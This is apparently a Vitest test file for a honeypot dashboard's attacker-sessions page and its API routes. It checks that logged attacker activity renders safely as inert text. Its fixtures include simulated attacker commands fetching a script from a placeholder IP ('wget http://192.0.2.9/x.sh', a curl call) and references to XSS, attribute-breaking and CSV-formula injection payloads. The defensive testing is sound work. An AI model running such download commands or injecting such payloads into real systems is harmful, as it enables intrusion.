// @vitest-environment jsdom
import { NextRequest } from "next/server"
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react"
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest"
import { SidebarProvider } from "@/components/ui/sidebar"
import { TooltipProvider } from "@/components/ui/tooltip"
import type { GideonEvent } from "@/lib/types"
import { ATTR_BREAK, BINARY, BINARY_SHOWN, CSV_FORMULA, JS_URL, SCRIPT, assertNoLiveMarkup } from "./payloads"
import { A, analysis, B, canary, ev, http, iso, MIN, newestFirst, SHA } from "./thread-events"

// The /sessions page on top of the real API routes, over events given here.
const log = vi.hoisted(() => ({ events: [] as unknown[], derived: new Map<string, unknown>(), loki: "" }))
vi.mock("@/lib/server/events", async (original) => ({
  ...(await original<typeof import("@/lib/server/events")>()),
  derivedFromEvents: log.derived,
  loadEvents: async () => ({ events: log.events, source: "log", file: "x" }),
}))
vi.mock("@/lib/server/geo", async (original) => ({ ...(await original<typeof import("@/lib/server/geo")>()), loadGeo: async () => null }))
vi.mock("@/lib/server/loki", async (original) => {
  const real = await original<typeof import("@/lib/server/loki")>()
  return { ...real, get LOKI_URL() { return log.loki } }
})

const nav = vi.hoisted(() => ({ search: "", went: [] as string[] }))
vi.mock("next/navigation", () => ({
  useSearchParams: () => new URLSearchParams(nav.search),
  usePathname: () => "/sessions",
  useRouter: () => ({ push: (u: string) => nav.went.push(u), replace: (u: string) => nav.went.push(u), refresh: () => {}, prefetch: () => {} }),
}))

import { GET as attackers } from "@/app/api/threads/route"
import { GET as attacker } from "@/app/api/threads/attacker/route"
import { GET as events } from "@/app/api/threads/events/route"
import { GET as related } from "@/app/api/threads/related/route"
import { GET as session } from "@/app/api/insights/session/route"

const ROUTES: Record<string, (req: NextRequest) => Response | Promise<Response>> = {
  "/api/threads": attackers,
  "/api/threads/attacker": attacker,
  "/api/threads/events": events,
  "/api/threads/related": related,
  "/api/insights/session": session,
  "/api/config/services": () => Response.json({ services: [] }),
}
const get = (url: string) => {
  const req = new NextRequest(new URL(url, "http://localhost"))
  return ROUTES[req.nextUrl.pathname]?.(req) ?? Response.json({ error: "not found" }, { status: 404 })
}

const NOW = Date.now()
const at = (m: number) => iso(NOW - m * MIN)
const set = (...list: GideonEvent[]) => void (log.events = newestFirst(list))

// The first import compiles the page, which can take longer than a test may.
beforeAll(async () => void (await import("@/app/sessions/page")), 60_000)
beforeEach(() => {
  localStorage.setItem("lang", "en")
  Element.prototype.scrollIntoView ??= () => {}
  log.derived.clear()
  log.loki = ""
  nav.search = "range=all"
  nav.went = []
  vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => get(String(input))))
})
afterEach(() => {
  cleanup()
  vi.unstubAllGlobals()
})

async function open(search: string) {
  nav.search = search
  const { default: SessionsPage } = await import("@/app/sessions/page")
  return render(
    <TooltipProvider>
      <SidebarProvider>
        <SessionsPage />
      </SidebarProvider>
    </TooltipProvider>,
  )
}
const paths = () => [...document.querySelectorAll("a")].map((a) => new URL(a.href))
const marks = () => [...document.querySelectorAll<HTMLElement>("[data-slot=thread-mark]")]

const CHAIN = [
  ev({ ID: "s1", DateTime: at(50), Status: "Start" }),
  ev({ ID: "s1", DateTime: at(49), User: "root", Password: "example" }),
  ev({ ID: "s1", DateTime: at(48), Command: "uname -a" }),
  ev({ ID: "s1", DateTime: at(47), Command: "wget http://192.0.2.9/x.sh", ArtifactURLs: ["http://192.0.2.9/x.sh"] }),
  ev({ ID: "s1", DateTime: at(46), Status: "End" }),
  analysis({ ID: "s1", DateTime: at(45) }),
  canary({ Protocol: "HTTP", Description: "Web decoy", ID: "h1", DateTime: at(20) }),
]

describe("the list", () => {
  it("ranks attackers and links each to its thread", async () => {
    set(...CHAIN, http({ SourceIp: B, DateTime: at(5) }))
    await open("range=all&stage=connect")
    await screen.findByText(A)
    const rows = within(screen.getByRole("table")).getAllByRole("row").slice(1)
    expect(rows.map((r) => (r.textContent!.includes(A) ? A : B))).toEqual([A, B])
    const link = paths().find((u) => u.searchParams.get("ip") === A)!
    expect(link.pathname).toBe("/sessions")
    expect(link.searchParams.get("stage")).toBeNull()
    expect(screen.getByText("2 attacker(s)")).toBeTruthy()
  })

  it("sorts by a column and filters through the URL", async () => {
    set(...CHAIN)
    await open("range=all")
    await screen.findByText(A)
    fireEvent.click(screen.getByRole("button", { name: /^Commands/ }))
    fireEvent.click(screen.getByRole("button", { name: "Has upload" }))
    expect(nav.went.map((u) => new URL(u, "http://localhost").search)).toEqual(["?range=all&sort=commands&dir=desc", "?range=all&upload=1"])
  })

  it.each(["range=all", `range=all&ip=${A}`])("says with Loki that it needs the log file (%s)", async (search) => {
    log.loki = "http://127.0.0.1:1"
    await open(search)
    await screen.findByText("Available with the log-file source")
    expect(document.querySelector("[data-slot=thread-session]")).toBeNull()
  })
})

describe("an attacker's thread", () => {
  it("opens from ?ip= with one lane per service and a named marker per stage", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    expect(screen.getByRole("heading", { name: A })).toBeTruthy()
    const lane = (name: string) => within(screen.getByRole("group", { name }))
    expect(within(screen.getByRole("group", { name: "SSH decoy" })).getAllByRole("button").length).toBeGreaterThan(4)
    expect(lane("Web decoy").getByRole("button", { name: /^Canary triggered/ })).toBeTruthy()
    for (const m of marks()) expect(m.getAttribute("aria-label")).toMatch(/ · .+ · ×\d/)
  })

  it("opens the event behind a marker, with a way back to the thread", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().some((m) => m.dataset.stage === "upload")).toBe(true))
    await act(async () => void fireEvent.click(marks().find((m) => m.dataset.stage === "upload")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("Event details"))
    expect(dialog.textContent).toContain("wget http://192.0.2.9/x.sh")
    expect(paths().every((u) => u.origin === location.origin)).toBe(true)
    await act(async () => void fireEvent.click(within(dialog).getByRole("button", { name: "Open attacker thread" })))
    expect(new URL(nav.went.at(-1)!, "http://localhost").searchParams.get("ip")).toBe(A)
  })

  it("replays an inferred web session", async () => {
    set(http({ DateTime: at(9), RequestURI: "/first" }), http({ DateTime: at(8), RequestURI: "/second" }))
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(document.querySelector("[data-slot=thread-session]")).toBeTruthy())
    await act(async () => void fireEvent.click(document.querySelector("[data-slot=thread-session]")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("/second"))
    expect(dialog.textContent).toContain("/first")
    const thread = paths().filter((u) => u.pathname === "/sessions" && dialog.textContent!.includes("Open attacker thread"))
    expect(thread.map((u) => u.searchParams.get("ip"))).toContain(A)
  })

  it("shows the session ID of a web session the log names", async () => {
    set(http({ DateTime: at(90), RequestURI: "/first", SessionID: "0123456789abcdef" }), http({ DateTime: at(8), RequestURI: "/second", SessionID: "0123456789abcdef" }))
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(document.querySelectorAll("[data-slot=thread-session]")).toHaveLength(1))
    await act(async () => void fireEvent.click(document.querySelector("[data-slot=thread-session]")!))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("Session ID: 0123456789abcdef"))
    expect(dialog.textContent).toContain("/first")
    expect(document.body.textContent).not.toContain("Put together by time")
  })

  it("links a login to its shell, each opening its own session", async () => {
    set(
      ev({ ID: "login", DateTime: iso(NOW - 9 * MIN), Status: "Stateless", User: SCRIPT, Password: "example" }),
      ev({ ID: "shell", SessionID: SCRIPT, DateTime: iso(NOW - 9 * MIN + 2000), Status: "Start", User: SCRIPT }),
      ev({ ID: "shell", SessionID: SCRIPT, DateTime: at(8), User: SCRIPT, Command: "uname -a" }),
    )
    await open(`range=all&ip=${A}`)
    await screen.findByText("Login → shell")
    const [link, ...rest] = document.querySelectorAll<HTMLElement>("[data-slot=login-link]")
    expect(rest).toEqual([])
    expect(link.textContent).toContain(SCRIPT)
    expect(document.querySelectorAll("[data-slot=thread-session]")).toHaveLength(2)
    assertNoLiveMarkup(document.body)
    await act(async () => void fireEvent.click(within(link).getByRole("button", { name: /^shell/ })))
    const dialog = await screen.findByRole("dialog")
    await waitFor(() => expect(dialog.textContent).toContain("uname -a"))
    assertNoLiveMarkup(document.body)
  })

  it("has no login panel without a link", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    expect(screen.queryByText("Login → shell")).toBeNull()
  })

  it("says so when the IP has no events", async () => {
    set(...CHAIN)
    await open(`range=all&ip=${B}`)
    await waitFor(() => expect(document.body.textContent).toContain(B))
    expect(document.querySelector("[data-slot=thread-session]")).toBeNull()
  })

  it("shows hostile values as text, with no links out", async () => {
    const e = { Description: SCRIPT, User: ATTR_BREAK, Password: CSV_FORMULA, Client: SCRIPT }
    set(
      ev({ ...e, ID: "x", DateTime: at(9), Status: "Start" }),
      ev({ ...e, ID: "x", DateTime: at(8), Command: `wget ${JS_URL}; ${BINARY}` }),
      ev({ ...e, ID: "x", DateTime: at(7), Command: `curl http://192.0.2.9/${ATTR_BREAK}`, ArtifactURLs: [`http://192.0.2.9/${ATTR_BREAK}`, JS_URL] }),
      ev({ ...e, ID: "x", DateTime: at(6), Artifact: { SHA256: SHA, Size: 10, MimeType: SCRIPT, Source: ATTR_BREAK } }),
      analysis({ ID: "x", DateTime: at(5), Description: SCRIPT, Analysis: { Status: "ok", Summary: SCRIPT, Risk: "high", RelatedIDs: [] } }),
      http({ Description: ATTR_BREAK, DateTime: at(4), RequestURI: JS_URL, UserAgent: SCRIPT }),
      http({ SourceIp: B, DateTime: at(3), UserAgent: SCRIPT }),
    )
    await open(`range=all&ip=${A}`)
    await waitFor(() => expect(marks().length).toBeGreaterThan(0))
    await waitFor(() => expect(document.body.textContent).toContain(BINARY_SHOWN))
    await waitFor(() => expect(document.body.textContent).toContain(ATTR_BREAK))
    await waitFor(() => expect(document.body.textContent).toContain(B)) // shares the User-Agent
    const text = document.body.textContent!
    for (const p of [SCRIPT, ATTR_BREAK, JS_URL, CSV_FORMULA]) expect(text).toContain(p)
    assertNoLiveMarkup(document.body)
    expect(paths().length).toBeGreaterThan(0)
    for (const u of paths()) {
      expect(u.origin).toBe(location.origin)
      expect(["/sessions", "/artifacts", "/events"]).toContain(u.pathname)
    }
  })
})

describe("the API", () => {
  it.each(["attacker", "events", "related"])("/api/threads/%s wants an IP", async (name) => {
    expect((await get(`/api/threads/${name}?range=all`)).status).toBe(400)
  })

  it.each(["/api/threads?range=all", `/api/threads/attacker?ip=${A}`, `/api/threads/events?ip=${A}`, `/api/threads/related?ip=${A}`])("%s says it is unavailable with Loki", async (url) => {
    log.loki = "http://127.0.0.1:1"
    expect(await (await get(url)).json()).toEqual({ unavailable: "loki" })
  })

  it("pages through attackers without repeats", async () => {
    set(...Array.from({ length: 25 }, (_, i) => ev({ ID: `s${i}`, SourceIp: `192.0.2.${i + 1}`, DateTime: at(i) })))
    const seen: string[] = []
    let cursor: string | null = ""
    while (cursor !== null) {
      const page: { items: { ip: string }[]; nextCursor: string | null } = await (await get(`/api/threads?range=all&pageSize=10&cursor=${cursor}`)).json()
      expect(page.items.length).toBeLessThanOrEqual(10)
      seen.push(...page.items.map((i) => i.ip))
      cursor = page.nextCursor
    }
    expect(seen).toHaveLength(25)
    expect(new Set(seen).size).toBe(25)
  })
})
